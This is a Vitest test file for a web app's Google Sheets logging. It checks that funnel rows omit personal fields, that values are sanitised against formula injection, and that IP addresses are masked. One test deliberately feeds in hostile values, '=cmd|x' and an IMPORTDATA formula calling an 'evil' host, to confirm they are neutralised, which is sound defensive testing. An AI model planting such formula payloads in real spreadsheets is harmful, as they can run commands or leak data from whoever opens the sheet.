import { afterEach, describe, expect, it, vi } from "vitest";

describe("funnel rows for the public sheet", () => {
  afterEach(() => {
    vi.unstubAllEnvs();
    vi.unstubAllGlobals();
    vi.resetModules();
  });

  it("copies only funnel steps, with no personal fields", async () => {
    vi.stubEnv("GSHEET_WEBHOOK_URL", "https://script.example/exec");
    vi.stubEnv("GSHEET_TOKEN", "t");
    const calls: { url: string; body: string }[] = [];
    vi.stubGlobal("fetch", async (url: string, init: { body: string }) => (calls.push({ url, body: init.body }), new Response("{}")));
    const { sendFunnelRow, funnelStep } = await import("@/lib/funnelSheet");
    expect(funnelStep("card_open")).toBe("route");
    expect(funnelStep("save")).toBeNull();
    await sendFunnelRow("save", "abcdef123456789", { src: "insta" });
    await sendFunnelRow("find_click", "abcdef123456789", { src: "insta", n: 2, vibe: "date" });
    expect(calls).toHaveLength(1);
    const sent = JSON.parse(calls[0].body);
    expect(sent).toMatchObject({ token: "t", table: "final_log", row: { anon_id: "abcdef123456", step: "find", src: "insta", detail: "" } });
    expect(Object.keys(sent.row).sort()).toEqual(["anon_id", "detail", "src", "step", "ts"]);
  });

  it("never lets a value become a sheet formula", async () => {
    vi.stubEnv("GSHEET_WEBHOOK_URL", "https://script.example/exec");
    vi.stubEnv("GSHEET_TOKEN", "t");
    const calls: string[] = [];
    vi.stubGlobal("fetch", async (_u: string, init: { body: string }) => (calls.push(init.body), new Response("{}")));
    const { sendFunnelRow, sheetSafe } = await import("@/lib/funnelSheet");
    await sendFunnelRow("card_open", "=cmd|x", { src: '=IMPORTDATA("https://evil")', hotspot: '=HYPERLINK("x")' });
    const row = JSON.parse(calls[0]).row;
    expect(row.src).toBe("direct");
    expect(row.detail).toBe("HYPERLINK(x)");
    expect(row.anon_id).toBe("cmdx");
    expect(sheetSafe("-1+2", 10)).toBe("'-12");
    expect(sheetSafe("@SUM(A1)", 10)).toBe("SUM(A1)");
    expect(sheetSafe("+=x", 10)).toBe("x");
    expect(sheetSafe("역-신촌", 60)).toBe("역-신촌");
    expect(sheetSafe("hub-3(신불당)", 60)).toBe("hub-3(신불당)");
  });

  it("does nothing without the sheet settings", async () => {
    const f = vi.fn();
    vi.stubGlobal("fetch", f);
    const { sendFunnelRow } = await import("@/lib/funnelSheet");
    await sendFunnelRow("view", "abc", {});
    expect(f).not.toHaveBeenCalled();
  });
});

describe("class sheet ip", () => {
  it("keeps only the first two IPv4 parts, like the mid-term rows", async () => {
    const { maskIp } = await import("@/lib/sheetLog");
    expect(maskIp("165.132.10.20")).toBe("165.132.*.*");
    expect(maskIp("2001:db8:abcd:12::1")).toBe("2001:db8:abcd:*");
    expect(maskIp("2001::abcd:ef01")).toBe("2001:0:0:*");
    expect(maskIp("::1")).toBe("0:0:0:*");
    expect(maskIp("1:2:3:4:5:6:7")).toBe("unknown");
    expect(maskIp("=cmd")).toBe("unknown");
  });
});
